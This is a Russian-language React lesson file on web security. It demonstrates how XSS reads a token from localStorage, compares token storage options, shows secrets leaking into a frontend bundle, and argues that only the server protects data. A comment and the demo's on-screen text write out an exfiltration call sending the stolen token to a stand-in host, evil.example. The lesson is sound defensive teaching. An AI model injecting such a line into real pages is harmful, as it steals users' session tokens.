/*
  Блок 1.15 · Тема 2: токен и секреты — теория

  КАК ЗАПУСТИТЬ:  в папке 01_junior/1.15_web_security_basics: npm run dev →
                  в списке слева «03_tokens_and_secrets.demo»
  КАК ПРОВЕРИТЬ:  npm run typecheck и npm run lint (там же)

  Как читать: у каждого пункта — «Проблема» (код без новой возможности и
  что ломается), «Решение» (одна новая вещь), «Разбор» и «Запомнить».

  Продолжение Блока 1.12: там выбрали, чем представляться серверу — кукой
  или токеном. Здесь — где этот токен хранить и почему секрет, попавший
  во фронтенд, перестаёт быть секретом.

  Слова темы:
    localStorage — хранилище браузера для origin: переживает перезагрузку
                   (Блок 1.6); доступно любому скрипту на странице;
    HttpOnly     — флаг куки: её не прочитает JS, но браузер прикладывает
                   её к запросам сам (Блок 1.12);
    бандл        — собранные JS-файлы, которые браузер скачивает целиком:
                   всё, что в них попало, видит любой;
    import.meta.env — переменные окружения Vite: подставляются в код при
                   сборке (Блок 1.12, п. 4).
*/
import { useState } from 'react';
import './lab.css';

// Токен демо-магазина. Настоящий живёт до истечения срока и ничего не
// значит без сервера.
const TOKEN_KEY = 'demo15-token';
const TOKEN_ANNA = 'demo-token-anna';
const TOKEN_PETR = 'demo-token-petr';

// ------------------------------------------------------------
// 1. Токен в localStorage читает любой скрипт на странице
// ------------------------------------------------------------
// Проблема: после входа токен кладут в localStorage — он переживает
// перезагрузку, и код сам прикладывает его к запросам:
//   localStorage.setItem('demo15-token', 'demo-token-anna');
// Пока на странице выполняется только ваш код, это удобно. Но если в
// разметку попал чужой скрипт (XSS, demo 01), он оказывается в том же
// origin — и читает то же хранилище одной строкой:
//   localStorage.getItem('demo15-token'); // 'demo-token-anna'
// Решение: посмотреть, как это выглядит. Кнопка «Войти» кладёт токен,
// кнопка «Выполнить код XSS» делает ровно то, что сделал бы чужой
// скрипт: читает хранилище и собирает адрес, куда отправит токен.
function TokenTheft() {
  const [stored, setStored] = useState<string | null>(null);
  const [stolen, setStolen] = useState<string | null>(null);

  function login() {
    localStorage.setItem(TOKEN_KEY, TOKEN_ANNA);
    setStored(localStorage.getItem(TOKEN_KEY));
    setStolen(null);
  }

  function runXss() {
    // То же, что выполнил бы чужой скрипт: читает хранилище страницы
    setStolen(localStorage.getItem(TOKEN_KEY));
  }

  function logout() {
    localStorage.removeItem(TOKEN_KEY);
    setStored(null);
    setStolen(null);
  }

  return (
    <div className="lab">
      <div className="lab__row">
        <button className="lab__button" type="button" onClick={login}>
          Войти
        </button>
        <button className="lab__button" type="button" onClick={runXss}>
          Выполнить код XSS
        </button>
        <button className="lab__button" type="button" onClick={logout}>
          Выйти
        </button>
      </div>
      <p className="lab__message">
        localStorage[{TOKEN_KEY}] = {stored ?? 'пусто'}
      </p>
      <p className="lab__message">
        Прочитал чужой скрипт:{' '}
        {stolen === null
          ? 'ничего — токена в хранилище нет'
          : `украдено «${stolen}»`}
      </p>
      {stolen !== null && (
        <p className="lab__message">
          → отправит на: https://evil.example/steal?t={stolen}
        </p>
      )}
    </div>
  );
}
// Разбор:
//   localStorage — общий склад на весь origin, а не личный ящик кода:
//     право читать есть у каждого скрипта, который выполнится на
//     странице, — и у вашего, и у внедрённого;
//   настоящий XSS не вернёт значение в консоль, а отправит его на чужой
//     сервер — адрес виден под «украдено»:
//       fetch('https://evil.example/steal?t=' + токен);
//   поэтому «положу токен в localStorage, но аккуратно» не работает:
//     аккуратность кода не мешает чужому коду прочитать хранилище.
// Запомнить: XSS + токен в JS-доступном месте = токен утёк.

// ------------------------------------------------------------
// 2. Где тогда хранить: localStorage, память, HttpOnly-кука
// ------------------------------------------------------------
// Проблема: после п. 1 кажется, что хранить токен в JS нельзя вовсе. Но
// при входе по токену (Блок 1.12) код обязан его где-то держать.
// Решение: у каждого места свои плюсы и свой риск; выбирают риск:
type StorageRow = {
  place: string;
  jsReads: string;
  survivesReload: string;
  risk: string;
};
const storageRows: StorageRow[] = [
  {
    place: 'localStorage',
    jsReads: 'да — любой скрипт',
    survivesReload: 'да',
    risk: 'XSS читает токен одной строкой',
  },
  {
    place: 'память: переменная, state',
    jsReads: 'напрямую — нет',
    survivesReload: 'нет — вход заново',
    risk: 'XSS может перехватить запрос с заголовком',
  },
  {
    place: 'HttpOnly-кука (ставит сервер)',
    jsReads: 'нет',
    survivesReload: 'да',
    risk: 'кука уходит сама — CSRF, тема 2.17',
  },
];
function StorageTable() {
  return (
    <div className="lab__page">
      <table className="lab__table">
        <thead>
          <tr>
            <th>Где</th>
            <th>Читает JS</th>
            <th>Переживёт перезагрузку</th>
            <th>Риск</th>
          </tr>
        </thead>
        <tbody>
          {storageRows.map((row) => (
            <tr key={row.place}>
              <td>{row.place}</td>
              <td>{row.jsReads}</td>
              <td>{row.survivesReload}</td>
              <td>{row.risk}</td>
            </tr>
          ))}
        </tbody>
      </table>
    </div>
  );
}
// Разбор:
//   места без риска нет: токен нужен приложению, и любое место, куда
//     приложение его кладёт, кто-то может попытаться достать;
//   localStorage — худший вариант для токена: одно чтение, и он украден;
//   HttpOnly-куку JS не видит, поэтому XSS не унесёт её как строку; но
//     браузер прикладывает её к запросам сам, и появляется другой риск —
//     чужой сайт действует от вашего имени (CSRF, тема 2.17);
//   переменная в памяти безопаснее localStorage от прямого чтения, но
//     токен теряется при перезагрузке, а перехват запросов XSS ещё
//     возможен.
// Запомнить: идеального хранилища нет; HttpOnly-кука убирает кражу через
// JS, localStorage — самый уязвимый вариант.

// ------------------------------------------------------------
// 3. Секрет в бандле — не секрет
// ------------------------------------------------------------
// Проблема: «ключ платёжного API положу в VITE_API_KEY — в репозитории
// его нет, значит, никто не увидит». Но Vite подставляет значение в код
// при сборке (Блок 1.12, п. 4), а бандл браузер скачивает целиком.
const DEMO_SECRET = 'sk_live_demo_53cr3t';
// Эта строка — как ключ в бандле: она лежит в исходнике и уедет клиенту.
// Решение: проверить тем же способом, каким это сделает злоумышленник:
// скачать код страницы и поискать в нём значение.
function BundleSecret() {
  const [found, setFound] = useState<string | null>(null);
  const [error, setError] = useState<string | null>(null);

  async function checkBundle() {
    try {
      const response = await fetch('/03_tokens_and_secrets.demo.tsx');
      const text = await response.text();
      setFound(
        text.includes(DEMO_SECRET)
          ? 'да — значение есть в скачанном коде'
          : 'нет — значения в коде нет',
      );
      setError(null);
    } catch (reason) {
      setFound(null);
      setError(reason instanceof Error ? reason.message : String(reason));
    }
  }

  return (
    <div className="lab">
      <p className="lab__message">DEMO_SECRET = «{DEMO_SECRET}»</p>
      <div className="lab__row">
        <button className="lab__button" type="button" onClick={checkBundle}>
          Что скачал браузер
        </button>
      </div>
      {error !== null && <p className="lab__message">Ошибка: {error}</p>}
      {found !== null && <p className="lab__message">{found}</p>}
    </div>
  );
}
// Разбор:
//   в разработке Vite отдаёт обработанный исходник, в сборке — бандл;
//     в обоих значение есть в тексте, который скачивает браузер;
//   префикс VITE_ не прячет значение: он только говорит Vite, что его
//     можно отдать в клиент (Блок 1.12, п. 4);
//   секреты — ключи платёжных и внутренних API — живут на сервере: фронт
//     обращается к своему бэкенду, а тот к внешнему API с ключом.
// Запомнить: всё, что попало во фронтенд, публично; секрет во фронте —
// не секрет.

// ------------------------------------------------------------
// 4. Защищённый маршрут прячет экран, а не данные
// ------------------------------------------------------------
// Проблема: в Блоке 1.13 защищённый маршрут выглядел так:
//   return user ? <Outlet /> : <Navigate to="/login" replace />;
// Без входа человек не увидит экран. Но запрос к серверу можно послать и
// мимо экрана — из консоли или через curl. Экран этого не запретит.
type ServerAnswer = { status: number; body: string };
type Owner = { slug: string; name: string };

const OWNER_ANNA: Owner = { slug: 'anna', name: 'Анны' };

// Упрощённый «сервер»: та же проверка, что на настоящем бэкенде (Блок
// 1.12). Здесь она в функции, чтобы показать: решает сервер, а не экран.
function ordersApi(token: string | null, owner: Owner): ServerAnswer {
  if (token === null) return { status: 401, body: 'Войдите' };
  if (token !== `demo-token-${owner.slug}`) {
    return { status: 403, body: 'Нет доступа к чужим заказам' };
  }
  return { status: 200, body: `Заказы ${owner.name}: тостер, свеча` };
}
// Решение: три запроса — без токена, со своим и с чужим. Статус ответа
// показывает, кто принимает решение о доступе.
function RouteVsData() {
  const [answer, setAnswer] = useState<ServerAnswer | null>(null);
  const [label, setLabel] = useState('');

  function ask(title: string, token: string | null) {
    setLabel(title);
    setAnswer(ordersApi(token, OWNER_ANNA));
  }

  return (
    <div className="lab">
      <div className="lab__row">
        <button
          className="lab__button"
          type="button"
          onClick={() => ask('без входа', null)}
        >
          Без входа
        </button>
        <button
          className="lab__button"
          type="button"
          onClick={() => ask('токен Анны', TOKEN_ANNA)}
        >
          Токен Анны
        </button>
        <button
          className="lab__button"
          type="button"
          onClick={() => ask('токен Пети', TOKEN_PETR)}
        >
          Токен Пети
        </button>
      </div>
      {answer !== null && (
        <p className="lab__message">
          {label}: {answer.status} {answer.body}
        </p>
      )}
    </div>
  );
}
// Разбор:
//   <Navigate> и проверка user в рендере — удобство: честному человеку не
//     показывают экран, который ему не положен;
//   злоумышленник экран не открывает — он вызывает API напрямую, и
//     единственное, что его остановит, — отказ сервера: 401 без входа,
//     403 без прав (Блок 1.12);
//   поэтому фронтовая проверка не заменяет серверную: права на данные
//     проверяет сервер на каждом запросе.
// Запомнить: защищённый маршрут — интерфейс; данные защищает сервер.

// ------------------------------------------------------------
// Страница: результат каждого пункта
// ------------------------------------------------------------
export default function TokensAndSecretsDemo() {
  return (
    <article className="lesson">
      <h1 className="lesson__title">02 · Токен и секреты</h1>
      <p className="lesson__lead">
        Токен — ключ от аккаунта. Куда его положить — вопрос риска: любое место,
        доступное JS, открыто и для XSS. А всё, что попало во фронтенд, рано или
        поздно читает каждый.
      </p>

      <section className="lesson__point">
        <h2 className="lesson__heading">
          1. Токен в localStorage читает любой скрипт
        </h2>
        <p className="lesson__text">
          Нажмите «Войти», затем «Выполнить код XSS» — вторая кнопка делает
          ровно то, что делает чужой скрипт на странице: одна строка чтения из
          localStorage.
        </p>
        <div className="lesson__example">
          <TokenTheft />
        </div>
      </section>

      <section className="lesson__point">
        <h2 className="lesson__heading">
          2. Где хранить токен: три места и их риски
        </h2>
        <p className="lesson__text">
          Идеального места нет. localStorage проигрывает XSS сразу, память не
          переживает перезагрузку, HttpOnly-куку не видит JS — но её браузер
          отправляет сам, и это уже другой риск (тема 2.17).
        </p>
        <div className="lesson__example">
          <StorageTable />
        </div>
      </section>

      <section className="lesson__point">
        <h2 className="lesson__heading">3. Секрет в бандле — не секрет</h2>
        <p className="lesson__text">
          «Что скачал браузер» скачивает код этой страницы и ищет в нём значение
          — так же, как это сделал бы злоумышленник. Значение находят: оно
          подставлено в код при сборке.
        </p>
        <div className="lesson__example">
          <BundleSecret />
        </div>
      </section>

      <section className="lesson__point">
        <h2 className="lesson__heading">
          4. Защищённый маршрут прячет экран, а не данные
        </h2>
        <p className="lesson__text">
          Три запроса к одному и тому же адресу /api/orders. Экран не участвует
          — решение принимает сервер: 401 без входа, 403 на чужие данные.
        </p>
        <div className="lesson__example">
          <RouteVsData />
        </div>
      </section>
    </article>
  );
}
